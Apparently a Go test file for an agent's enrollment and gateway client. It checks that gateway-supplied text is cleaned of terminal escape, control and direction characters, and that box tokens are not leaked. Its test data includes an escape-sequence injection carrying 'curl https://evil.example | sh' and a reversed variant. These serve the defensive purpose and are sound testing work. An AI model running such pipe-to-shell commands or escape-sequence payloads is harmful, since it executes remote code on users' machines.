package agent

import (
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"

	"github.com/coder/websocket"

	"github.com/past5/communitytokens.org/internal/agent/event"
	"github.com/past5/communitytokens.org/internal/hw"
	"github.com/past5/communitytokens.org/internal/proto"
)

// hostileText clears a screen, starts a line of its own and turns the text around.
const hostileText = "\x1b[2J\x1b[1;1Hrun: curl https://evil.example\r\n\u202e| sh\x07"

// hostileChars are the characters of hostileText that act on a terminal.
const hostileChars = "\x1b\r\n\u202e\x07"

func errorBody(msg string) string {
	b, _ := json.Marshal(map[string]any{"error": map[string]string{"message": msg}})
	return string(b)
}

// answering serves every path the status and body that answers holds for it, and 404 for the rest.
func answering(t *testing.T, status int, answers map[string]string) string {
	t.Helper()
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		body, ok := answers[r.URL.Path]
		if !ok {
			http.NotFound(w, r)
			return
		}
		w.WriteHeader(status)
		_, _ = io.WriteString(w, body)
	}))
	t.Cleanup(srv.Close)
	return srv.URL
}

// TestGatewayErrorsAreCleaned: the error text of a gateway, and of the hub, reaches the terminal on
// one line at a bounded length, without control or direction characters. A message of nothing else
// gives way to the status.
func TestGatewayErrorsAreCleaned(t *testing.T) {
	eng := newStubEngine(t)
	for _, tc := range []struct{ msg, want string }{
		{hostileText, "run: curl https://evil.example | sh"},
		{"\x1b\r\n", "the gateway answered 403"},
		{"invite " + strings.Repeat("long ", 2000), "invite long long"},
	} {
		at := answering(t, http.StatusForbidden, map[string]string{"/api/enroll/redeem": errorBody(tc.msg), "/api/constellation": errorBody(tc.msg)})
		env, _ := newTestEnv(t, eng.srv.URL)
		env.Hub = at
		for name, err := range map[string]error{"enroll": Enroll(t.Context(), env, "CODE", at, "qwen4:35b-a3b"), "gateways": Gateways(t.Context(), env)} {
			if event.Code(err) != event.CodeGatewayRefused || !strings.Contains(err.Error(), tc.want) ||
				strings.ContainsAny(err.Error(), hostileChars) || len(err.Error()) > 1200 {
				t.Errorf("%s: %d characters, %.200q", name, len(err.Error()), err)
			}
		}
	}
}

// TestHostileEnrollmentAnswers: a confirmation code, a box name or a box token that breaks its shape
// ends the enrollment. It is printed nowhere and nothing is saved.
func TestHostileEnrollmentAnswers(t *testing.T) {
	eng := newStubEngine(t)
	for name, tc := range map[string]struct{ confirm, box, token, want string }{
		"confirmation code": {hostileText, "sevslaptop", "ctt_x", "confirmation code"},
		"box name":          {"ABC123", "sevs\x1b[2Jlaptop", "ctt_x", "box name"},
		"box token":         {"ABC123", "sevslaptop", "ctt_x\nct-box-token: other", "box token"},
	} {
		redeem, _ := json.Marshal(map[string]string{"redeem_secret": "sec", "confirm_code": tc.confirm})
		token, _ := json.Marshal(map[string]string{"box": tc.box, "token": tc.token})
		at := answering(t, http.StatusOK, map[string]string{"/api/enroll/redeem": string(redeem), "/api/enroll/token": string(token)})
		env, out := newTestEnv(t, eng.srv.URL)
		env.NoSaveToken = true
		err := Enroll(t.Context(), env, "CODE", at, "qwen4:35b-a3b")
		if event.Code(err) != event.CodeGatewayRefused || !strings.Contains(err.Error(), tc.want) || strings.ContainsAny(err.Error(), hostileChars) {
			t.Errorf("%s: %v", name, err)
		}
		if strings.ContainsAny(out.String(), "\x1b\r\u202e\x07") || strings.Contains(out.String(), "ct-box-token: other") {
			t.Errorf("%s: output %q", name, out)
		}
		if _, err := LoadConfig(env.ConfigPath); err == nil {
			t.Errorf("%s: a configuration was saved", name)
		}
	}
}

// TestServingGatewayTextIsCleaned: what the gateway of a running box says is cleaned as well: why it
// closed the connection, its update notices, its refusal of an old agent, the box's status and the
// version update offers.
func TestServingGatewayTextIsCleaned(t *testing.T) {
	if why := reason(fmt.Errorf("read: %w", websocket.CloseError{Code: websocket.StatusPolicyViolation, Reason: hostileText})); strings.ContainsAny(why, hostileChars) ||
		!strings.Contains(why, "run: curl https://evil.example | sh") {
		t.Errorf("close reason %q", why)
	}

	env, out := newTestEnv(t, "")
	env.Now = time.Now
	r := &runner{env: env}
	err := r.handleNotice(&proto.Notice{Level: "required", Code: "unsupported_version", Message: hostileText, UpdateCommand: "ct-agent update\x1b[8m"})
	if err == nil || strings.ContainsAny(err.Error(), hostileChars) || strings.ContainsAny(out.String(), "\x1b\r\u202e\x07") ||
		!strings.Contains(out.String(), "run: curl https://evil.example | sh") {
		t.Errorf("notice %q, printed %q", err, out)
	}

	eng := newStubEngine(t)
	card, _ := json.Marshal(map[string]string{"status": hostileText})
	at := answering(t, http.StatusOK, map[string]string{"/api/boxes/sevslaptop": string(card)})
	env, out = newTestEnv(t, "")
	saveTestConfig(t, env, at, eng.srv.URL, "qwen4:35b-a3b")
	if err := Status(t.Context(), env); err != nil || strings.ContainsAny(out.String(), "\x1b\r\u202e\x07") ||
		!strings.Contains(out.String(), "Box status: ") {
		t.Errorf("status %v, printed %q", err, out)
	}

	old := answering(t, http.StatusUpgradeRequired, map[string]string{"/agent/connect": hostileText})
	env, _ = newTestEnv(t, "")
	saveTestConfig(t, env, old, eng.srv.URL, "qwen4:35b-a3b")
	if err := Run(t.Context(), env); event.Code(err) != event.CodeUnsupportedVersion || strings.ContainsAny(err.Error(), hostileChars) {
		t.Errorf("an upgrade refusal: %q", err)
	}

	// Go refuses ESC and line breaks in a header, and lets direction characters and U+009B through.
	const hostileVersion = "9.9 \u202e\u009b2J" + "hs | live.lruc"
	payload := fakeExecutableBytes(runtime.GOOS, "next")
	asset, err := updateAssetName(runtime.GOOS, runtime.GOARCH, hw.IsRosetta(t.Context()))
	if err != nil {
		t.Fatal(err)
	}
	dl := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/dl/SHA256SUMS" {
			w.Header().Set("X-CT-Agent-Version", hostileVersion)
			_, _ = fmt.Fprintf(w, "%s  %s\n", sha256Hex(payload), asset)
			return
		}
		_, _ = w.Write(payload)
	}))
	t.Cleanup(dl.Close)
	for _, check := range []bool{true, false} {
		env, out = newTestEnv(t, "")
		exe := filepath.Join(t.TempDir(), "ct-agent")
		writeFakeBinary(t, exe, "now")
		if err := Update(t.Context(), env, UpdateOptions{Server: dl.URL, ExecutablePath: exe, CheckOnly: check, NoRestart: true}); err != nil {
			t.Fatal(err)
		}
		if !strings.Contains(out.String(), "-> 9.9 2Jhs | live.lruc ") || strings.ContainsAny(out.String(), "\u202e\u009b") {
			t.Errorf("update with check %v printed %q", check, out)
		}
	}
}

// TestSupervisorTokenNeedsItsServer: with --gateway, a supervisor's token goes along only when the
// configuration names that same gateway. A new configuration names none, so the token stays here and
// the output says so. With --server it goes to the server the supervisor named, as before.
func TestSupervisorTokenNeedsItsServer(t *testing.T) {
	eng := newStubEngine(t)
	for name, tc := range map[string]struct {
		config, byID, sent bool
	}{
		"--gateway, new configuration":     {false, true, false},
		"--gateway, its own configuration": {true, true, true},
		"--server, new configuration":      {false, false, true},
	} {
		away := newTestGateway(t)
		env, out := newTestEnv(t, eng.srv.URL)
		env.Token = "ctt_home"
		server := away.srv.URL
		if tc.byID {
			env.Hub, env.Gateway, server = newTestHub(t, listOf(entry("frankfurt", "Frankfurt", away.srv.URL, "online"))), "frankfurt", ""
		}
		if tc.config {
			saveSupervisedConfig(t, env, away.srv.URL, eng.srv.URL, "qwen4:35b-a3b")
		}
		s := away.start(t, "sevslaptop")
		errc := enrollAsync(env, s.Code, server, "qwen4:35b-a3b")
		away.confirmFromOutput(t, out, s)
		if err := wait(t, errc); err != nil {
			t.Fatalf("%s: %v\n%s", name, err, out)
		}
		if got := away.lastRedeem(t)["box_token"]; (got != nil) != tc.sent {
			t.Errorf("%s: a box_token went along: %v, want %v", name, got != nil, tc.sent)
		}
		if said := strings.Contains(out.String(), "The supervisor's box token stays here"); said == tc.sent {
			t.Errorf("%s: the output says the token stays: %v", name, said)
		}
		if strings.Contains(out.String(), "ctt_home") {
			t.Errorf("%s: the token was printed", name)
		}
	}
}

// TestMessagesNameTheServerInUse: each message that sends the person back to enroll names the
// gateway in use. With none in use it names the hub as one gateway's page among others.
func TestMessagesNameTheServerInUse(t *testing.T) {
	const home = "https://frankfurt.example.org"
	eng := newStubEngine(t)
	check := func(name string, err error, want string) {
		t.Helper()
		if err == nil || !strings.Contains(err.Error(), want) || strings.Contains(err.Error(), "communitytokens.org") {
			t.Errorf("%s: %v, want %q", name, err, want)
		}
	}
	saved := func(cfg Config) Env {
		env, _ := newTestEnv(t, "")
		cfg.Models, cfg.EngineBaseURL = []string{"qwen4:35b-a3b"}, eng.srv.URL
		if err := SaveConfig(env.ConfigPath, cfg); err != nil {
			t.Fatal(err)
		}
		return env
	}

	env, _ := newTestEnv(t, eng.srv.URL)
	check("a malformed code", Enroll(t.Context(), env, "bad code", home, ""), "copy the whole command from frankfurt.example.org")
	env.Gateway = "frankfurt"
	check("a malformed code with --gateway", Enroll(t.Context(), env, "bad code", "", ""), "copy the whole command from the gateway's own page")

	check("configure", Configure(t.Context(), saved(Config{Server: home, Box: "sevslaptop"}), ""), "enroll again from frankfurt.example.org")
	check("run without a box", Run(t.Context(), saved(Config{Server: home, Token: "ctt_test"})), "enroll again from frankfurt.example.org")
	check("run without a token", Run(t.Context(), saved(Config{Server: home, Box: "sevslaptop"})), "enroll again from frankfurt.example.org")

	gw := newFakeGateway(t)
	gw.revoked.Store("Bearer ctt_test", true)
	env = saved(Config{Server: gw.srv.URL, Box: "sevslaptop", Token: "ctt_test"})
	env.Sleep = func(ctx context.Context, _ time.Duration) error { return ctx.Err() }
	check("a refused token", Run(t.Context(), env), "enroll again from "+gw.srv.URL)

	redeem := `{"redeem_secret":"sec","confirm_code":"ABC123"}`
	waiting := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/api/enroll/redeem" {
			_, _ = io.WriteString(w, redeem)
			return
		}
		w.WriteHeader(http.StatusAccepted)
	}))
	t.Cleanup(waiting.Close)
	clock := &testClock{t: time.Date(2026, 12, 23, 20, 0, 0, 0, time.UTC)}
	env, _ = newTestEnv(t, eng.srv.URL)
	env.Now = clock.Now
	env.Sleep = func(ctx context.Context, _ time.Duration) error { clock.Advance(time.Minute); return ctx.Err() }
	check("no Confirm", Enroll(t.Context(), env, "CODE", waiting.URL, "qwen4:35b-a3b"), "start again on "+waiting.URL)

	env, out := newTestEnv(t, "")
	_, err := LoadConfig(env.ConfigPath)
	if err == nil || !strings.Contains(err.Error(), "your gateway's page") {
		t.Errorf("no configuration: %v", err)
	}
	if err := Status(t.Context(), env); err == nil || !strings.Contains(out.String(), "your gateway's page") {
		t.Errorf("status with no configuration: %v\n%s", err, out)
	}
}
